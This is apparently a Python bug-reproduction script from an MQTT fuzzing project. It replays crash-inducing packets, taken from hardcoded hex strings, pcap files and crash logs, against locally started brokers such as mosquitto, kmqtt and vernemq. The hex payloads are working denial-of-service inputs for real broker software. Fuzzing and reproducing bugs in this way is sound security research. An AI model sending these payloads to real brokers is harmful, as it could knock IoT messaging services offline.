import socket
import time
import select
import binascii
import os
import dpkt
import re
import subprocess

from scapy.layers.inet import IP, TCP
from scapy.layers.l2 import Ether
from scapy.all import *
# from libs.utils import start_mqtt_broker


def send_and_recv(sock, pkt, sleep_time=0.02, delay_time=2):
    time.sleep(sleep_time)
    try:
        sock.send(pkt)
    except ConnectionRefusedError:
        print('\033[31mCRASH!!!FOLLOWING PACKETS CAUSED CRASH!!!\033[0m')
        print(pkt)
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/connectionrefused/')
        # self.Fuzzing_Var.crash_count += 1
        sock.close()
        return 1
    except ConnectionResetError:
        print('\033[31mConnection closed after sending the payload\033[0m')
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/connectionreset/')
        sock.close()
        return -1
    except BrokenPipeError:
        print('\033[31mBrokenPipeError: [Errno 32] Broken pipe\033[0m')
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/brokenpipe/')
        sock.close()
        return -1
    except OSError:
        print('\033[31mOSError: [Errno 22] Invalid argument\033[0m')
        print('\033[31mError packets:\033[0m', pkt)
        sock.close()
        # self.Fuzzing_Var.total_protocol_error += 1
        return -1
    # except ValueError:
    #     print('\033[31mValueError: non-hexadecimal number found in fromhex() arg\033[0m')
    #     print('\033[31mError packets:\033[0m', raw)
    #     sock.close()

    ready = select.select([sock], [], [], delay_time)

    if ready[0]:
        try:
            recv = sock.recv(1024)
            print('\033[32mresponse: %s\033[0m' % binascii.hexlify(recv))
            # self.Fuzzing_Var.current_response_pkt = str(binascii.hexlify(recv))
            current_response_pkt = binascii.hexlify(recv)
            return 0
        except socket.timeout:
            print('\033[31mtime out!\033[0m')  # 会发生吗？
            sock.close()
            return -1
        except ConnectionResetError:
            print('\033[31mConnection closed after sending the payload\033[0m')
            sock.close()
            return -1
    else:
        print('\033[31mError:\t\t\tBroker was not ready for reading.Shutdown this sock\033[0m')
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/timeout/')
        sock.close()
        return -1


def save_as_pcap(raw, path, pcap_index):

    file_name = path + pcap_index

    # 创建pcap数据包
    # mqtt_binary = bytes.fromhex(raw)
    packet = Ether() / IP() / TCP(sport=1883, dport=12345, flags="P") / Raw(load=raw)

    # 写入pcap文件
    try:
        wrpcap("{}.pcap".format(file_name), packet, append=False)
    except Exception:
        with open('{}.txt'.format(file_name), 'w') as f:
            f.write(str(raw))
        with open('{}.pcaptxt'.format(file_name), 'w') as f:
            f.write(str(packet))


def extract_hex_strings(file_path):
    hex_strings = []

    with open(file_path, 'r', encoding='utf-8') as file:
        lines = file.readlines()

        i = 0
        while i < len(lines):
            # Skip the timestamp line
            if lines[i].strip().isdigit():
                i += 1

            # Skip the bytearray string line
            if lines[i].strip().startswith("b'") and lines[i].strip().endswith("'"):
                i += 1

            # Extract the hex string
            if lines[i].strip().startswith("10") and len(lines[i].strip()) % 2 == 0:
                hex_strings.append(lines[i].strip())

            i += 1

    return hex_strings


def decode_mqtt_packets(hex_data):
    data = bytes.fromhex(hex_data)
    packets = []
    i = 0
    while i < len(data):
        # 第一个字节是固定头，包含数据包类型和标志位
        packet_type = data[i] >> 4
        # 接下来的字节是剩余长度
        remaining_length, remaining_length_size = decode_remaining_length(data[i+1:])
        # 计算数据包的总长度
        packet_length = 1 + remaining_length_size + remaining_length
        # 提取数据包
        packet = data[i:i+packet_length]
        packets.append(packet.hex())
        # 移动到下一个数据包
        i += packet_length
    return packets


def decode_remaining_length(data):
    multiplier = 1
    value = 0
    index = 0
    while True:
        byte = data[index]
        value += (byte & 127) * multiplier
        if (byte & 128) == 0:
            break
        multiplier *= 128
        index += 1
    return value, index + 1


def start_mqtt_broker(broker_exe):
    try:
        proc = subprocess.Popen(broker_exe.split(), stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        print(proc)
        print("Waiting for broker to start")
        time.sleep(5)
        while True:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            try:
                s.connect(('127.0.0.1', 1883))
                s.close()
                print('start success')
                break
            except ConnectionRefusedError:
                time.sleep(0.5)
                print("trying...")
        return proc

    except FileNotFoundError:
        print("The mqtt broker command/location you provided does not exist.")
        exit()


def bug_re_for_dos(broker_cmd="mosquitto -c /etc/mosquitto/conf.d/mos.conf -p 1883"):
    proc = start_mqtt_broker(broker_cmd)

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    pkt_hex = "104400044d5154540582fa110e1171cd54b2170019012766dd9a85001847784870326a5243485053473068344d49346d4561437341000f764b4f4969557658534d3472337738104000044d51545405c2d0c312113939170019002139392239392737373732000c6a48646e793650687233426d00057465737431000c7465737470617373776f7264102e00044d51545405c2b56800000c6135714141774e7a737a716a00057465737431000c7465737470617373776f7264103400044d51545405c20a7412113130170019002131302231302739393939000000057465737431000c7465737470617373776f7264105000044d51545405d624e500000c4b536b69317146664b75584d0000112f646576696365732f6d652f7374617465000c6920616d202f2c2e7465737400057465737431000c7465737470617373776f7264"
    pkt = binascii.unhexlify(pkt_hex)

    send_and_recv(s, pkt)
    s.close()

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    pkt_hex = "104400044d5154540582fa110e1171cd54b2170019012766dd9a85001847784870326a5243485053473068344d49346d4561437341000f764b4f4969557658534d3472337738104000044d51545405c2d0c312113939170019002139392239392737373732000c6a48646e793650687233426d00057465737431000c7465737470617373776f7264102e00044d51545405c2b56800000c6135714141774e7a737a716a00057465737431000c7465737470617373776f7264103400044d51545405c20a7412113130170019002131302231302739393939000000057465737431000c7465737470617373776f7264105000044d51545405d624e500000c4b536b69317146664b75584d0000112f646576696365732f6d652f7374617465000c6920616d202f2c2e7465737400057465737431000c7465737470617373776f7264"
    pkt = binascii.unhexlify(pkt_hex)

    send_and_recv(s, pkt)
    s.close()


def is_mqtt(data):
    # MQTT控制报文的类型
    mqtt_control_packet_types = {
        1: 'CONNECT',
        2: 'CONNACK',
        3: 'PUBLISH',
        4: 'PUBACK',
        5: 'PUBREC',
        6: 'PUBREL',
        7: 'PUBCOMP',
        8: 'SUBSCRIBE',
        9: 'SUBACK',
        10: 'UNSUBSCRIBE',
        11: 'UNSUBACK',
        12: 'PINGREQ',
        13: 'PINGRESP',
        14: 'DISCONNECT'
    }
    if len(data) < 2:
        return False
    packet_type = (data[0] & 0xF0) >> 4
    return mqtt_control_packet_types[packet_type]
    # return packet_type in mqtt_control_packet_types

def pcap_to_mqtt_hex(file_path):
    with open(file_path, 'rb') as f:
        pcap = dpkt.pcap.Reader(f)
        for timestamp, buf in pcap:
            eth = dpkt.ethernet.Ethernet(buf)
            if isinstance(eth.data, dpkt.ip.IP):
                ip = eth.data
                if isinstance(ip.data, dpkt.tcp.TCP):
                    tcp = ip.data
                    mqtt_data = tcp.data
                    if is_mqtt(mqtt_data):
                        hex_data = mqtt_data.hex()
                        print(f"Timestamp: {timestamp}, MQTT Hex Data: {hex_data}")
                        return hex_data

def process_directory(directory):
    hex_list = []
    for root, _, files in os.walk(directory):
        for file in files:
            if file.endswith('.pcap'):
                file_path = os.path.join(root, file)
                print(f"Processing file: {file_path}")
                hex_list.append(pcap_to_mqtt_hex(file_path))
    return hex_list


def check_sut_status(proc):
    print(proc.poll())
    if proc.poll() is None:
        proc.kill()
        return False

    if proc.poll() < 0:
        proc.kill()
        return True
    else:
        proc.kill()
        return False


def bug_re_for_crash_pcap(pcap_dict="./kmqtt_crash", broker_cmd="./kmqtt-broker.kexe"):
    # proc = start_mqtt_broker(broker_cmd)
    # print(proc.poll())


    # 读取crash_pcap目录下的所有pcap文件，并将数据包内容转为hex
    dict_path = pcap_dict
    # directory = 'crash_pcap'
    hex_list = process_directory(dict_path)


    # 发给数据包，并获取broker状态
    for hex_data in hex_list:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.settimeout(0.1)

        try:
            s.connect(("127.0.0.1", 1883))
        except ConnectionRefusedError:
            print('socket connect fail...retrying')

        # 判断是什么类型的数据包
        if len(hex_data) < 2:
            continue

        packet_type = (int(hex_data[0], 16) & 0xF0) >> 4

        if packet_type == 1:
            # CONNECT pkt
            send_and_recv(s, binascii.unhexlify(hex_data))
        else:
            # 先发送一个正常的CONNECT pkt
            send_and_recv(s, binascii.unhexlify("107600044d51545405d695f4301701225ef026000c77365858696b52535571586d001535766249704d766945744844465a6b4c4444565861275846d83e000566616b65310000112f646576696365732f6d652f737461746500096920616d207465737400057465737431000c7465737470617373776f7264"))

            send_and_recv(s, binascii.unhexlify(hex_data))

        s.close()

        # # 判断broker是否崩溃
        # if check_sut_status(proc):
        #     # 将复现结果写入csv文件
        #     # 第一列为数据包类型，第二列为数据包内内容，第二列为复现结果
        #     with open(dict_path+"result.csv", "w") as f:
        #         for hex_d in hex_list:
        #             f.write(packet_type + ", " + hex_d + ", True\n")
        # else:
        #     with open(dict_path+"result.csv", "w") as f:
        #         for hex_d in hex_list:
        #             f.write(packet_type + ", " + hex_d + ", False\n")


def bug_re_for_crash_log(file_path, is_spilit=False):
    # proc = start_mqtt_broker(broker_cmd)
    # print(proc.poll())

    # 从log中提取hex数据包
    hex_list = extract_hex_strings(file_path)

    # if is_spilit:
    #     # 拆分每一行的hex数据包
    #     for sequence_index in range(len(hex_list)):
    #         hex_list[sequence_index] = decode_mqtt_packets(hex_list[sequence_index])

    # 发给数据包，并获取broker状态
    for hex_data in hex_list:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.settimeout(0.1)

        try:
            s.connect(("127.0.0.1", 1883))
        except ConnectionRefusedError:
            print('socket connect fail...retrying')

        # # 判断是什么类型的数据包
        # if len(hex_data) < 2:
        #     continue
        #
        # packet_type = (int(hex_data[0], 16) & 0xF0) >> 4
        #
        # if packet_type == 1:
        #     # CONNECT pkt
        #     send_and_recv(s, binascii.unhexlify(hex_data))
        # else:
        #     # 先发送一个正常的CONNECT pkt
        #     send_and_recv(s, binascii.unhexlify("107600044d51545405d695f4301701225ef026000c77365858696b52535571586d001535766249704d766945744844465a6b4c4444565861275846d83e000566616b65310000112f646576696365732f6d652f737461746500096920616d207465737400057465737431000c7465737470617373776f7264"))

        send_and_recv(s, binascii.unhexlify(hex_data))

        s.close()

        # # 判断broker是否崩溃
        # if check_sut_status(proc):
        #     # 将复现结果写入csv文件
        #     # 第一列为数据包类型，第二列为数据包内内容，第二列为复现结果
        #     with open(dict_path+"result.csv", "w") as f:
        #         for hex_d in hex_list:
        #             f.write(packet_type + ", " + hex_d + ", True\n")
        # else:
        #     with open(dict_path+"result.csv", "w") as f:
        #         for hex_d in hex_list:
        #             f.write(packet_type + ", " + hex_d + ", False\n")


def bug_re_for_crash_hex_sequence(pkt_hex):
    # 发给数据包，并获取broker状态
    # for hex_sequence in hex_list:
        # proc = start_mqtt_broker(broker_cmd)
        # print(proc.poll())

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')


    hex_sequence = decode_mqtt_packets(pkt_hex)
    for hex_data in hex_sequence:
        send_and_recv(s, binascii.unhexlify(hex_data))
    s.close()

    # # 判断broker是否崩溃
    # if check_sut_status(proc):
    #     # 将复现结果写入csv文件
    #     # 第一列为数据包类型，第二列为数据包内内容，第二列为复现结果
    #     with open(dict_path+"result.csv", "w") as f:
    #         for hex_d in hex_list:
    #             # 将hex_d转换回str
    #             # hex_d = ''.join(hex_d)
    #             f.write(''.join(hex_d) + ", True\n")

    # time.sleep(1)


def bug_re_for_crash_log_split(dict_path, broker_cmd="./kmqtt-broker.kexe"):
    # for i in range(10):
    # 从log中提取hex数据包
    hex_list = extract_hex_strings(dict_path + "crash.log")

    # 拆分每一行的hex数据包
    for sequence_index in range(len(hex_list)):
        # print(hex_list[sequence_index])
        # try:
        #     hex_list[sequence_index] = decode_mqtt_packets(hex_list[sequence_index])
        # except:
        #     print(f"decode error: {hex_list[sequence_index]}")
        try:
            hex_sequence = decode_mqtt_packets(hex_list[sequence_index])
        except:
            hex_sequence = [hex_list[sequence_index]]
        # 发给数据包，并获取broker状态
        # for hex_sequence in hex_list:
        proc = start_mqtt_broker(broker_cmd)
        print(proc.poll())

        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.settimeout(0.1)

        try:
            s.connect(("127.0.0.1", 1883))
        except ConnectionRefusedError:
            print('socket connect fail...retrying')

        for hex_data in hex_sequence:
            print(hex_data)
            send_and_recv(s, binascii.unhexlify(hex_data))
        s.close()

        # 判断broker是否崩溃
        if check_sut_status(proc):
            # 将复现结果写入csv文件
            # 第一列为数据包类型，第二列为数据包内内容，第二列为复现结果
            with open(dict_path+f"result.csv", "a") as f:
                    f.write(hex_list[sequence_index] + "\n")

        time.sleep(1)

        # time.sleep(10)


def bug_re_for_crash_hex(broker_cmd="./kmqtt-broker.kexe"):
    proc = start_mqtt_broker(broker_cmd)
    print(proc.poll())

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    # 读取crash_pcap目录下的所有pcap文件，并将数据包内容转为hex
    dict_path = "./kmqtt_crash"
    # directory = 'crash_pcap'
    hex_list = process_directory(dict_path)

    # 发给数据包，并获取broker状态
    for hex_data in hex_list:
        # 判断是什么类型的数据包
        if len(hex_data) < 2:
            continue

        packet_type = (int(hex_data[0], 16) & 0xF0) >> 4

        if packet_type == 1:
            # CONNECT pkt
            send_and_recv(s, binascii.unhexlify(hex_data))
        else:
            # 先发送一个正常的CONNECT pkt
            send_and_recv(s, binascii.unhexlify("104d51545404020000000000"))
            send_and_recv(s, binascii.unhexlify(hex_data))
        # print(proc.poll())
        # if proc.poll() < 0:
        #     print("True")
        #     proc.kill()
        #     proc = start_mqtt_broker(broker_cmd)
        # else:
        #     print("False")
        #     proc.kill()
        #     proc = start_mqtt_broker(broker_cmd)


def convert_hexlog_to_pcap(path):
    hex_list = extract_hex_strings(path + "crash.log")
    for sequence_index in range(len(hex_list)):
        hex_data = hex_list[sequence_index]
        save_as_pcap(hex_data, path, f"{sequence_index}")
    #     try:
    #         hex_sequence = decode_mqtt_packets(hex_list[sequence_index])
    #     except:
    #         hex_sequence = [hex_list[sequence_index]]


def bug_re_for_crash_hex_sequence_log(dict_path, broker_cmd="./kmqtt-broker.kexe"):
    # for i in range(10):
    # 从log中提取hex数据包
    # hex_list = extract_hex_strings(dict_path + "crash.log")
    #log由多行组成，每行为一个数据包
    with open(dict_path + "crash.log", 'r') as f:
        # 删除换行符
        hex_list = f.read().splitlines()
        # hex_list = f.readlines()

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    for hex_data in hex_list:
        print(hex_data)
        send_and_recv(s, binascii.unhexlify(hex_data))
    s.close()

    # # 拆分每一行的hex数据包
    # for sequence_index in range(len(hex_list)):
    #
    #     # 发给数据包，并获取broker状态
    #     # for hex_sequence in hex_list:
    #     proc = start_mqtt_broker(broker_cmd)
    #     print(proc.poll())
    #
    #     s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    #     # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    #     s.settimeout(0.1)
    #
    #     try:
    #         s.connect(("127.0.0.1", 1883))
    #     except ConnectionRefusedError:
    #         print('socket connect fail...retrying')
    #
    #     for hex_data in hex_sequence:
    #         print(hex_data)
    #         send_and_recv(s, binascii.unhexlify(hex_data))
    #     s.close()

        # # 判断broker是否崩溃
        # if check_sut_status(proc):
        #     # 将复现结果写入csv文件
        #     # 第一列为数据包类型，第二列为数据包内内容，第二列为复现结果
        #     with open(dict_path+f"result.csv", "a") as f:
        #             f.write(hex_list[sequence_index] + "\n")
        #
        # time.sleep(1)






if __name__ == "__main__":
    # bug_re_for_dos()
    # bug_re_for_crash_pcap()
    # bug_re_for_crash_hex()
    # bug_re_for_crash_log_split("./vernemq/crash/", "sudo vernemq start")
    # convert_hexlog_to_pcap("./vernemq/crash/")
    save_as_pcap("104400044d51545405d648ef0000000000112f646576696365732f6d652f7374617465000c6920616d202f2c2e7465737400057465737431000c7465737470617373776f7264", "./", "0")
    # file_path = 'crash.log'
    # hex_strings = extract_hex_strings(file_path)
    #
    # print(hex_strings)
    # hex_data = "102e00044d51545405c2478c00000c544a5267794164353763793700057465737431000c7465737470617373776f7264826f4054020b0100326d795f746f7069632d2d2d3132393737323433323731313939323338323336363030323438353933333732393138373732380000326d795f746f7069632d2d2d31323937373234333237313139393233383233363630303234383539333337323931383737323800"
    # bug_re_for_crash_hex_sequence(hex_data)
    # packets = decode_mqtt_packets(hex_data)
    # for packet in packets:
    #     print(packet)